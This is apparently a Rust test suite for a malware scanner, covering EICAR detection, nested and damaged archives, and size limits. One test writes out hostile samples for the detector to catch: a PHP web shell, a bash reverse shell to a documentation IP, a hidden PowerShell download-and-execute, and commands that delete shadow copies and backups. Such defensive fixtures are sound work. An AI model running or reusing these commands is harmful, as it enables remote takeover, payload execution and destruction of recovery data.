#![allow(clippy::unwrap_used)]

use std::io::{Cursor, Write};

use flate2::{Compression, write::GzEncoder};
use hexawall_core::{DetectionSource, FileReport, IssueKind, Limits, Verdict};
use hexawall_engine::Engine;
use proptest::prelude::*;
use zip::{ZipWriter, write::SimpleFileOptions};

/// Built at run time so no source file contains the full string.
fn eicar() -> Vec<u8> {
    [
        r"X5O!P%@AP[4\PZX54(P^)7CC)7}$",
        "EICAR-STANDARD-ANTIVIRUS",
        "-TEST-FILE!$H+H*",
    ]
    .concat()
    .into_bytes()
}

fn scan_with(limits: Limits, name: &str, data: &[u8]) -> FileReport {
    let engine = Engine::builtin().unwrap();
    engine.session(limits).scan_bytes(name, data)
}

fn scan(name: &str, data: &[u8]) -> FileReport {
    scan_with(Limits::default(), name, data)
}

fn zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut writer = ZipWriter::new(Cursor::new(Vec::new()));
    for (name, data) in entries {
        writer
            .start_file(*name, SimpleFileOptions::default())
            .unwrap();
        writer.write_all(data).unwrap();
    }
    writer.finish().unwrap().into_inner()
}

fn gzip(data: &[u8]) -> Vec<u8> {
    let mut encoder = GzEncoder::new(Vec::new(), Compression::default());
    encoder.write_all(data).unwrap();
    encoder.finish().unwrap()
}

fn tar(name: &str, data: &[u8]) -> Vec<u8> {
    let mut builder = tar::Builder::new(Vec::new());
    let mut header = tar::Header::new_ustar();
    header.set_size(data.len() as u64);
    header.set_mode(0o644);
    builder.append_data(&mut header, name, data).unwrap();
    builder.into_inner().unwrap()
}

fn has_issue(report: &FileReport, kind: IssueKind) -> bool {
    report.issues.iter().any(|i| i.kind == kind)
}

#[test]
fn exact_test_file_matches_by_hash() {
    let report = scan("eicar.com", &eicar());
    assert_eq!(report.verdict(), Verdict::Malicious);
    assert_eq!(report.detections[0].source, DetectionSource::Hash);
}

#[test]
fn modified_test_file_matches_by_rule() {
    let mut data = eicar();
    data.extend_from_slice(b"\r\n");
    let report = scan("eicar.com", &data);
    assert_eq!(report.verdict(), Verdict::Malicious);
    assert_eq!(report.detections[0].source, DetectionSource::Yara);
    assert_eq!(report.detections[0].rule, "EICAR_Test_File");
}

#[test]
fn document_that_quotes_the_test_string_is_clean() {
    let mut data = b"The test string is: ".to_vec();
    data.extend(eicar());
    assert_eq!(scan("notes.md", &data).verdict(), Verdict::Clean);
}

#[test]
fn ordinary_and_empty_files_are_clean() {
    assert_eq!(scan("a.txt", b"hello").verdict(), Verdict::Clean);
    assert_eq!(scan("a.txt", b"").verdict(), Verdict::Clean);
    assert_eq!(
        scan("a.zip", &zip(&[("a.txt", b"hello")])).verdict(),
        Verdict::Clean
    );
}

#[test]
fn unmarked_rules_are_only_suspicious() {
    let rule = r#"rule weak { strings: $a = "needle" condition: $a }"#;
    let engine = Engine::new(rule, &[]).unwrap();
    let report = engine
        .session(Limits::default())
        .scan_bytes("a.txt", b"a needle");
    assert_eq!(report.verdict(), Verdict::Suspicious);
}

#[test]
fn finds_malware_inside_nested_archives() {
    let inner = zip(&[("readme.txt", b"hi"), ("bad.com", &eicar())]);
    let data = gzip(&tar("dir/inner.zip", &inner));
    let report = scan("sample.tgz", &data);
    assert_eq!(report.verdict(), Verdict::Malicious);
    assert_eq!(
        report.detections[0].member.as_deref(),
        Some("sample.tar/dir/inner.zip/bad.com")
    );
}

#[test]
fn nesting_beyond_the_limit_is_not_clean() {
    let mut data = eicar();
    for _ in 0..7 {
        data = gzip(&data);
    }
    let report = scan("deep.gz", &data);
    assert_eq!(report.verdict(), Verdict::Unscannable);
    assert!(has_issue(&report, IssueKind::LimitExceeded));
}

#[test]
fn archive_bomb_stops_at_the_ratio_limit() {
    let data = gzip(&vec![0; 64 * 1024 * 1024]);
    let report = scan("bomb.gz", &data);
    assert!(has_issue(&report, IssueKind::LimitExceeded));
}

#[test]
fn total_unpacked_size_is_bounded() {
    let limits = Limits {
        max_unpacked_size: 1000,
        ..Limits::default()
    };
    let block = [7u8; 600];
    let data = zip(&[("a", &block), ("b", &block), ("c.com", &eicar())]);
    let report = scan_with(limits, "a.zip", &data);
    assert_eq!(report.verdict(), Verdict::Unscannable);
}

#[test]
fn entry_count_is_bounded() {
    let limits = Limits {
        max_archive_entries: 1,
        ..Limits::default()
    };
    let data = zip(&[("a", b"1"), ("b", b"2")]);
    assert!(has_issue(
        &scan_with(limits, "a.zip", &data),
        IssueKind::LimitExceeded
    ));
}

#[test]
fn damaged_archives_are_not_clean() {
    let full = zip(&[("a.txt", b"hello")]);
    assert!(has_issue(&scan("a.zip", &full[..30]), IssueKind::Corrupt));

    let packed = gzip(b"hello world, this will be cut short");
    let cut = &packed[..packed.len() - 12];
    assert!(has_issue(&scan("a.gz", cut), IssueKind::Corrupt));
}

#[test]
fn duplicate_entry_names_cannot_hide_malware() {
    let mut data = zip(&[("aaaa.com", &eicar()), ("bbbb.com", b"harmless")]);
    while let Some(at) = data.windows(8).position(|w| w == b"bbbb.com") {
        data[at..at + 8].copy_from_slice(b"aaaa.com");
    }
    assert_ne!(scan("a.zip", &data).verdict(), Verdict::Clean);
}

#[test]
fn encrypted_entries_are_reported() {
    let mut data = zip(&[("secret.txt", b"hello")]);
    // Set the "encrypted" flag in the local and central headers.
    let central = data
        .windows(4)
        .position(|w| w == [b'P', b'K', 1, 2])
        .unwrap();
    data[6] |= 1;
    data[central + 8] |= 1;
    let report = scan("a.zip", &data);
    assert!(has_issue(&report, IssueKind::Encrypted));
    assert_eq!(report.verdict(), Verdict::Unscannable);
}

/// Makes every test file count as a large one.
fn tiny_memory() -> Limits {
    Limits {
        max_in_memory_size: 16,
        ..Limits::default()
    }
}

fn scan_disk_file(limits: Limits, name: &str, data: &[u8]) -> FileReport {
    let engine = Engine::builtin().unwrap();
    engine
        .session(limits)
        .scan_file(name, &mut tempfile_with(data))
}

/// Marked data at a place where only a complete scan would find it.
const MARKER: &str = r#"rule marker { strings: $a = "find-this-marker" condition: $a }"#;

#[test]
fn large_files_are_checked_completely() {
    let report = scan_disk_file(tiny_memory(), "a", &eicar());
    assert_eq!(report.verdict(), Verdict::Malicious);

    // Twelve megabytes, with the marker across the border of two blocks.
    let mut data = vec![b'.'; 12 * 1024 * 1024 + 5];
    let clean = scan_disk_file(tiny_memory(), "a", &data);
    assert_eq!(clean.verdict(), Verdict::Clean);
    assert_eq!(clean.size, data.len() as u64);
    assert_eq!(clean.sha256, scan("a", &data).sha256);

    let engine = Engine::new(MARKER, &[]).unwrap();
    for at in [0, 4 * 1024 * 1024 - 8, 8 * 1024 * 1024 - 1, data.len() - 16] {
        data.fill(b'.');
        data[at..at + 16].copy_from_slice(b"find-this-marker");
        let report = engine
            .session(tiny_memory())
            .scan_file("a", &mut tempfile_with(&data));
        assert_eq!(report.verdict(), Verdict::Suspicious, "marker at {at}");
    }
}

fn bzip2(data: &[u8]) -> Vec<u8> {
    let mut encoder = bzip2::write::BzEncoder::new(Vec::new(), bzip2::Compression::fast());
    encoder.write_all(data).unwrap();
    encoder.finish().unwrap()
}

fn xz(data: &[u8]) -> Vec<u8> {
    let options = lzma_rust2::XzOptions::with_preset(1);
    let mut encoder = lzma_rust2::XzWriter::new(Vec::new(), options).unwrap();
    encoder.write_all(data).unwrap();
    encoder.finish().unwrap()
}

fn zstd(data: &[u8]) -> Vec<u8> {
    ruzstd::encoding::compress_to_vec(data, ruzstd::encoding::CompressionLevel::Fastest)
}

fn seven_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut writer = sevenz_rust2::ArchiveWriter::new(Cursor::new(Vec::new())).unwrap();
    for (name, data) in entries {
        let entry = sevenz_rust2::ArchiveEntry::new_file(name);
        writer.push_archive_entry(entry, Some(*data)).unwrap();
    }
    writer.finish().unwrap().into_inner()
}

fn deb(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut data = b"!<arch>\n".to_vec();
    for (name, content) in entries {
        let size = content.len();
        writeln!(
            data,
            "{name:<16}{:<12}{:<6}{:<6}{:<8}{size:<10}`",
            0, 0, 0, 100_644
        )
        .unwrap();
        data.extend_from_slice(content);
        if size % 2 == 1 {
            data.push(b'\n');
        }
    }
    data
}

/// The same content in every supported format.
fn packages(content: &[u8]) -> Vec<(&'static str, Vec<u8>)> {
    let files: &[(&str, &[u8])] = &[("readme.txt", b"hi"), ("bad.com", content)];
    let inner = tar("bad.com", content);
    vec![
        ("a.zip", zip(files)),
        ("a.7z", seven_zip(files)),
        ("a.tar", inner.clone()),
        ("a.tar.gz", gzip(&inner)),
        ("a.tar.bz2", bzip2(&inner)),
        ("a.tar.xz", xz(&inner)),
        ("a.tar.zst", zstd(&inner)),
        (
            "a.deb",
            deb(&[
                ("debian-binary", b"2.0\n"),
                ("odd", b"odd"),
                ("data.tar.xz", &xz(&inner)),
            ]),
        ),
    ]
}

#[test]
fn finds_malware_in_every_archive_format() {
    for (name, data) in packages(&eicar()) {
        let report = scan(name, &data);
        assert_eq!(report.verdict(), Verdict::Malicious, "{name}: {report:?}");
        let member = report.detections[0].member.as_deref().unwrap();
        assert!(member.ends_with("bad.com"), "{name}: {member}");
    }
    for (name, data) in packages(b"harmless") {
        let report = scan(name, &data);
        assert_eq!(report.verdict(), Verdict::Clean, "{name}: {report:?}");
    }
}

#[test]
fn archives_too_large_for_memory_are_unpacked_too() {
    for (name, data) in packages(&eicar()) {
        let report = scan_disk_file(tiny_memory(), name, &data);
        assert_eq!(report.verdict(), Verdict::Malicious, "{name}: {report:?}");
    }
    for (name, data) in packages(b"harmless") {
        let report = scan_disk_file(tiny_memory(), name, &data);
        assert_eq!(report.verdict(), Verdict::Clean, "{name}: {report:?}");
        assert_eq!(report.size, data.len() as u64, "{name}");
    }
}

#[test]
fn large_zip_inside_an_archive_is_reported() {
    let inner = zip(&[("bad.com", &eicar())]);
    let report = scan_disk_file(tiny_memory(), "a.tar", &tar("inner.zip", &inner));
    assert!(has_issue(&report, IssueKind::LimitExceeded), "{report:?}");
}

#[test]
fn every_part_of_a_joined_archive_is_read() {
    for pack in [gzip, bzip2, xz, zstd] {
        let mut data = pack(b"harmless");
        data.extend(pack(&eicar()));
        // The parts form one file, so the test string follows the first part.
        let engine = Engine::new(MARKER, &[]).unwrap();
        assert_eq!(
            engine
                .session(Limits::default())
                .scan_bytes("a", &data)
                .verdict(),
            Verdict::Clean
        );
        let mut data = pack(b"harmless");
        data.extend(pack(b"find-this-marker"));
        let report = engine.session(Limits::default()).scan_bytes("a", &data);
        assert_eq!(report.verdict(), Verdict::Suspicious);
    }
}

#[test]
fn archives_attached_to_programs_are_opened() {
    let mut program = vec![0; 4096];
    program[..4].copy_from_slice(b"\x7fELF");
    // A signature without an archive behind it, as unpacking programs contain.
    program[100..106].copy_from_slice(b"7z\xbc\xaf\x27\x1c");
    assert_eq!(scan("setup", &program).verdict(), Verdict::Clean);
    for archive in [
        zip(&[("bad.com", &eicar())]),
        seven_zip(&[("bad.com", &eicar())]),
    ] {
        let mut data = program.clone();
        data.extend(archive);
        let report = scan("setup", &data);
        assert_eq!(report.verdict(), Verdict::Malicious, "{report:?}");
    }
}

#[test]
fn formats_that_cannot_be_opened_are_reported() {
    let report = scan("a.rar", b"Rar!\x1a\x07\x01\x00 and more");
    assert_eq!(report.verdict(), Verdict::Unscannable);
    assert!(has_issue(&report, IssueKind::Unsupported));
}

#[test]
fn attack_scripts_are_suspicious_but_text_about_them_is_not() {
    let script = |name, text: &str| {
        let report = scan(name, text.as_bytes());
        let rules: Vec<_> = report.detections.iter().map(|d| d.rule.clone()).collect();
        assert!(report.verdict() < Verdict::Malicious);
        rules.join(",")
    };
    let get = "_GET";
    assert_eq!(
        script("a.php", &format!("<?php system(${get}['c']); ?>")),
        "Web_Shell_PHP"
    );
    assert_eq!(script("a.php", &format!("<?php echo ${get}['c']; ?>")), "");
    let shell = "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1";
    assert_eq!(
        script("a.sh", &format!("#!/bin/sh\n{shell}\n")),
        "Reverse_Shell_Script"
    );
    assert_eq!(
        script(
            "notes.md",
            &format!("{}{shell}", "About shells. ".repeat(400))
        ),
        ""
    );
    let hidden = "powershell -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.1/a')\"";
    assert_eq!(script("a.bat", hidden), "Hidden_PowerShell_Download");
    assert_eq!(
        script(
            "a.ps1",
            "powershell -File build.ps1; Invoke-WebRequest $url"
        ),
        ""
    );
    let backups = "vssadmin delete shadows /all /quiet\nwbadmin delete catalog -quiet";
    assert_eq!(script("a.bat", backups), "Deletes_Backups");
}

fn tempfile_with(data: &[u8]) -> std::fs::File {
    let mut file = tempfile::tempfile().unwrap();
    file.write_all(data).unwrap();
    std::io::Seek::rewind(&mut file).unwrap();
    file
}

proptest! {
    #![proptest_config(ProptestConfig::with_cases(64))]

    #[test]
    fn damaged_archives_never_panic(
        kind in 0..8usize,
        flips in proptest::collection::vec((any::<proptest::sample::Index>(), any::<u8>()), 1..16),
    ) {
        let (name, mut data) = packages(b"hello hello hello").swap_remove(kind);
        for (index, value) in flips {
            let at = index.index(data.len());
            data[at] = value;
        }
        let engine = Engine::builtin().unwrap();
        let _ = engine.session(Limits::default()).scan_bytes(name, &data);
        let _ = engine.session(tiny_memory()).scan_file(name, &mut tempfile_with(&data));
    }
}
